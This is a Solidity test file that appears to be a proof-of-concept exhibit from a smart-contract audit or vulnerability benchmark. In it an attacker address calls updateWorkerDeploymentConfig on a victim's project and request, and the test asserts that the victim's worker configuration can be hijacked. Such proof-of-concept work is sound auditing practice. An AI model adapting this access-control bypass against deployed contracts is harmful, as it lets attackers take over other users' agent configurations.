// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L02_r1 is ExhibitHarness {
    function _setupVictimRequest(address victim) private returns (bytes32 pid, bytes32 reqId) {
        blueprint.addPaymentAddress(address(mockToken));
        pid = keccak256("victim-project-l02");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            pid, "base64Proposal", victim, "serverURL", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        (bytes32 pid, bytes32 reqId) = _setupVictimRequest(victim);

        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid, reqId, "attackerConfig"
        );

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "bypass failed: attacker should hijack config if ownership check corrupted");
    }
}
